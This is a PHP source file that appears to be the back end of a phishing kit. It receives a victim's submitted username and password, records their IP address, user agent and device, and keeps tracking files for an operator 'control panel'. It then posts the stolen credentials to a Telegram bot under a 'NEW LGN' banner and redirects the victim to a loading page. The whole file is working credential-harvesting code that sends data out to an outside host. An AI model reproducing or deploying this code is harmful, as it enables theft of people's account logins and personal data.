<?php
include 'config.php';
include 'utils.php';

if ($_SERVER["REQUEST_METHOD"] == "POST") {
    $username = $_POST['berzername'];
    $password = $_POST['passwort'];
    $ip = $_SERVER['REMOTE_ADDR'];
    $user_agent = $_SERVER['HTTP_USER_AGENT'];
    $device = getDeviceDetails($user_agent);
    
    $data_dir = __DIR__ . '/data';
    if (!file_exists($data_dir)) mkdir($data_dir, 0777, true);
    
    // Update tracking for control panel
    $user_file = $data_dir . '/user_' . md5($ip) . '.json';
    $user_data = file_exists($user_file) ? json_decode(file_get_contents($user_file), true) : [];
    $user_data['ip'] = $ip;
    $user_data['last_seen'] = time();
    $user_data['user_agent'] = $user_agent;
    $user_data['device'] = $device;
    file_put_contents($user_file, json_encode($user_data));

    $file = $data_dir . "/status_" . md5($ip) . ".txt";
    file_put_contents($file, "wait");

    $protocol = isset($_SERVER['HTTPS']) && $_SERVER['HTTPS'] === 'on' ? "https" : "http";
    $host = $_SERVER['HTTP_HOST'];
    $path = dirname($_SERVER['PHP_SELF']);
    if ($path == '/' || $path == '\\') {
        $path = '';
    } else {
        $path = rtrim($path, '/');
    }
    $baseUrl = $protocol . "://" . $host . $path;

    $message = "🔒 **NEW LGN BY @notewithoutpad**\n";
    $message .= "👤 **Username:** " . $username . "\n";
    $message .= "🔑 **Password:** " . $password . "\n";
    $message .= "🌍 **IP:** " . $ip . "\n";
    $message .= "📱 **Device:** " . $device . "\n";
    $controlPanelUrl = $baseUrl . "/controlpanel.php?ip=" . $ip;

$url = "https://api.telegram.org/bot" . $botToken . "/sendMessage";

$data = [
    'chat_id' => $chatId,
    'text' => $message,
    'parse_mode' => 'Markdown',
    'reply_markup' => json_encode([
        'inline_keyboard' => [
            [
                [
                    'text' => '🕹 Lmanetta',
                    'url' => $controlPanelUrl
                ]
            ]
        ]
    ])
];


    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $data);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, false);
    $response = curl_exec($ch);
    curl_close($ch);

    header("Location: loading.php");
    exit();
}
?>